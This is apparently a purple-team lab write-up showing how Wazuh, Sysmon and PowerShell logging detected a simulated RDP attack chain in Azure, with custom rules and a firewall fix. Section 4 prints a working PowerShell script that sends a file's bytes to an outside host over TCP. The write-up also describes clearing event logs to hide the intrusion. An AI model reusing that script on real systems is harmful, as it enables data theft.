# End-to-End RDP Attack Simulation & Detection with Wazuh

A hands-on purple-team lab simulating a full Remote Desktop Protocol (RDP) attack chain in Azure—from brute-force and privilege escalation to PowerShell data exfiltration and log clearing—complete with custom Wazuh correlation rules, Sysmon telemetry, and a real-world brute-force catch.

---

## Table of Contents

- [Lab Architecture](#lab-architecture)
- [Environment Setup](#environment-setup)
- [Custom Wazuh Detection Rules](#custom-wazuh-detection-rules)
- [Attack Chain Simulation](#attack-chain-simulation)
  - [1. RDP Logon (Initial Access)](#1-rdp-logon-initial-access)
  - [2. Privilege Escalation](#2-privilege-escalation)
  - [3. File Access Discovery](#3-file-access-discovery)
  - [4. PowerShell Script Block & Network Exfiltration](#4-powershell-script-block--network-exfiltration)
  - [5. Defense Evasion (Log Clearing)](#5-defense-evasion-log-clearing)
- [Bonus: Real-World Brute-Force Catch](#bonus-real-world-brute-force-catch)
- [Mitigation & Remediation](#mitigation--remediation)
- [Key Takeaways](#key-takeaways)

---

## Lab Architecture

- **Cloud Provider:** Microsoft Azure
- **SIEM / XDR:** Wazuh Manager (deployed on Ubuntu VM — `CCF-Ubuntu`)
- **Victim Host:** Windows Server VM (`CCF-windows` / agent `Windows_agent`, internal IP `172.16.0.4`)
- **Telemetry Sources:**
  - Windows Security Event Logs (Event IDs `4624`, `4625`, `4663`, `1102`, `104`)
  - PowerShell Operational Logs (Event ID `4104` — Script Block Logging)
  - Sysmon (Event ID `3` — Network Connection)
- **Attacker IP (Simulated):** `196.220.136.124`

![Lab Architecture Overview](images/fig1.png)

---

## Environment Setup

1. Provisioned an Azure Virtual Network containing an Ubuntu VM hosting the **Wazuh Manager** and a Windows VM running the **Wazuh Agent**.
2. Installed and configured **Sysmon** on the Windows endpoint to capture process creation and outbound network connections.
3. Enabled **PowerShell Script Block Logging** and **Object Access Auditing** (for sensitive file tracking via Windows Event ID `4663`).
4. Created local accounts to simulate the attack chain:
   - `WORKGROUP\Intern` (low-privilege initial access account)
   - `CCF-windows\Kevin` (IT Manager / elevated account)
5. Placed a mock sensitive document at:
   ```text
   C:\Users\Kevin\Desktop\Corporate\Internal only\Trade secret.docx
   ```

![Azure VMs and Wazuh Agent Connection](images/fig2.png)

---

## Custom Wazuh Detection Rules

To chain each stage of the attack together inside Wazuh, custom XML rules were added under `local_rules.xml` targeting Windows Security events, PowerShell Script Block logs, and Sysmon network telemetry.

![Custom Wazuh Rules Overview](images/fig3.png)

> **Rule Highlights:**
> - **RDP Logon Rule:** Flags successful RDP logons from external IPs (`WORKGROUP\Intern`).
> - **Privilege Escalation Rule:** Correlates logon to the IT Manager account (`Kevin`) from a recent brute-force source IP (`196.220.136.124`).
> - **Rule ID `100105` (PowerShell Exfiltration):** Detects `powershell.exe` initiating an outbound TCP connection via Sysmon Event ID `3`.
>   - **Groups:** `local, windows, rdp_attack_chain, powershell, sysmon`

---

## Attack Chain Simulation

### 1. RDP Logon (Initial Access)

After simulated brute-force activity, the attacker authenticated via Remote Desktop Connection (RDP) using the low-privilege `Intern` account from `196.220.136.124`.

- **Wazuh Alert ID:** `1798393220.31986947`
- **Rule Description:** `User: WORKGROUP\Intern logged using Remote Desktop Connection (RDP) from ip:196.220.136.124.`
- **Account Name:** `Intern` | **Domain:** `CCF-windows` | **Logon ID:** `0x1A368A`
- **Security ID (SID):** `S-1-5-21-1955443868-3768461903-3639294691-1000`

![RDP Logon Alert](images/image_786ddd.png)

---

### 2. Privilege Escalation

Next, the attacker pivoted into the elevated IT Manager account (`Kevin`). Wazuh correlated the logon with the prior brute-force source IP and flagged Event ID `4624`.

- **Wazuh Alert ID:** `1798393336.32071376`
- **Rule Description:** `Privilege Escalation: Logon to IT Manager account (Kevin) from recent brute-force IP 196.220.136.124`
- **Account Name:** `Kevin` | **Domain:** `CCF-windows` | **Logon ID:** `0x2ACACF`
- **Security ID (SID):** `S-1-5-21-1955443868-3768461903-3639294691-500`

![Privilege Escalation Alert Header](images/image_786af6.png)
![Kevin Account Logon Details](images/image_786dd6.png)

**Assigned Elevated Privileges (`data.win.eventdata.privilegeList`):**
- `SeSecurityPrivilege`
- `SeTakeOwnershipPrivilege`
- `SeLoadDriverPrivilege`
- `SeBackupPrivilege`
- `SeRestorePrivilege`
- `SeDebugPrivilege`
- `SeSystemEnvironmentPrivilege`
- `SeImpersonatePrivilege`
- `SeDelegateSessionUserImpersonatePrivilege`

![Assigned Elevated Privileges](images/image_786d9c.png)

---

### 3. File Access Discovery

With elevated privileges, the attacker used PowerShell to access the target document. Windows Object Access Auditing captured the attempt under **Event ID `4663`**.

- **Subject User:** `Kevin` (`Logon ID: 0x2ACACF`)
- **Process Name:** `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` (`PID: 0x3340`)
- **Object Name:** `C:\Users\Kevin\Desktop\Corporate\Internal only\Trade secret.docx`
- **Access Mask:** `0x1` (ReadData)

![Event ID 4663 File Access](images/image_786aef.png)

---

### 4. PowerShell Script Block & Network Exfiltration

PowerShell **Script Block Logging** captured the raw exfiltration script reading the file bytes and opening a raw TCP socket to send the data to the attacker's listener on port `4444`:

```powershell
$attackerIP = "196.220.136.124"
$port = 4444
$file = "C:\Users\Kevin\Desktop\Corporate\Internal only\Trade secret.docx"
$bytes = [System.IO.File]::ReadAllBytes($file)
$client = New-Object System.Net.Sockets.TCPClient($attackerIP, $port)
$stream = $client.GetStream()
$stream.Write($bytes, 0, $bytes.Length)
```

![PowerShell Script Block Logging](images/image_786ad4.png)

Simultaneously, **Sysmon Event ID `3`** triggered custom Wazuh rule **`100105`**:

- **Wazuh Alert ID:** `1798393502.32214520`
- **Rule ID:** `100105`
- **Rule Description:** `PowerShell Exfiltration Suspected: C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe (PID: 13120) connected to 196.220.136.124:4444`
- **Source:** `172.16.0.4:62652` (`CCF-windows`) → **Destination:** `196.220.136.124:4444` (`TCP`)

![Sysmon Exfiltration Alert Rule 100105](images/image_786ab7.png)

---

### 5. Defense Evasion (Log Clearing)

To cover their tracks after exfiltrating the file, the attacker cleared both the Windows Security audit log and other Windows event logs. Wazuh captured these immediately under built-in rules **`63103`** and **`63104`**.

| Timestamp | Agent | Rule Description | Rule Level | Rule ID | User |
| :--- | :--- | :--- | :---: | :---: | :--- |
| Dec 27, 2026 @ 18:45:49.790 | `Windows_agent` | The audit log was cleared | 5 | `63103` | `Kevin` |
| Dec 27, 2026 @ 18:45:54.889 | `Windows_agent` | A Windows log file was cleared | 5 | `63104` | `Kevin` |
| Dec 27, 2026 @ 18:46:27.635 | `Windows_agent` | A Windows log file was cleared | 5 | `63104` | `Kevin` |
| Dec 27, 2026 @ 18:46:45.192 | `Windows_agent` | A Windows log file was cleared | 5 | `63104` | `Kevin` |

![Windows Event Logs Cleared](images/image_786a9a.png)

---

## Bonus: Real-World Brute-Force Catch

Because RDP (TCP port `3389`) was briefly exposed to the internet for the lab, Wazuh also caught **real-world automated brute-force attempts** against the VM.

- **Wazuh Rules Triggered:**
  - `60122` — *Logon Failure - Unknown user or bad password*
  - `60104` — *Windows audit failure event*
- **Source IP:** `39.174.236.152`

![Real-World Brute-Force Alerts](images/image_786a94.png)

### Threat Intelligence Lookup (VirusTotal)

Checking `39.174.236.152` on VirusTotal confirmed it as a known malicious/suspicious source:
- **Detections:** `2 / 92` security vendors flagged as malicious (`CRDF`: Malicious, `MalwareURL`: Malware; `Gridinsoft` & `SOCRadar`: Suspicious)
- **CIDR Block:** `39.172.0.0/14`
- **ASN:** `AS 56041` (*China Mobile Communications corporation*)
- **Country:** CN

![VirusTotal Reputation for 39.174.236.152](images/image_786a9b.png)

---

## Mitigation & Remediation

To block the attacking subnet immediately, an inbound **Azure Network Security Group (NSG)** deny rule was added with higher priority than the default RDP allow rule:

| Priority | Name | Port | Protocol | Source | Destination | Action |
| :---: | :--- | :---: | :---: | :--- | :---: | :---: |
| **280** | `Block-malicious-IP` | `3389` | `TCP` | `39.128.0.0/10` | `Any` | **Deny** |
| 300 | `RDP` | `3389` | `TCP` | `Any` | `Any` | Allow |

![Azure NSG Inbound Port Rule](images/image_786a39.png)

---

## Key Takeaways

- **Defense in Depth Works:** Combining Windows Security logs (`4624`, `4663`), PowerShell Script Block Logging (`4104`), and Sysmon network telemetry (`Event ID 3`) makes it nearly impossible for an attacker to exfiltrate data silently.
- **Centralized Logging Defeats Log Clearing:** Even when `Kevin` cleared the local Windows audit and event logs, Wazuh had already ingested the alerts in real time.
- **Never Expose RDP Directly:** Exposing port `3389` to `0.0.0.0/0` invites automated global brute-forcing within minutes. Always restrict RDP behind a VPN, Azure Bastion, or strict IP allowlists.
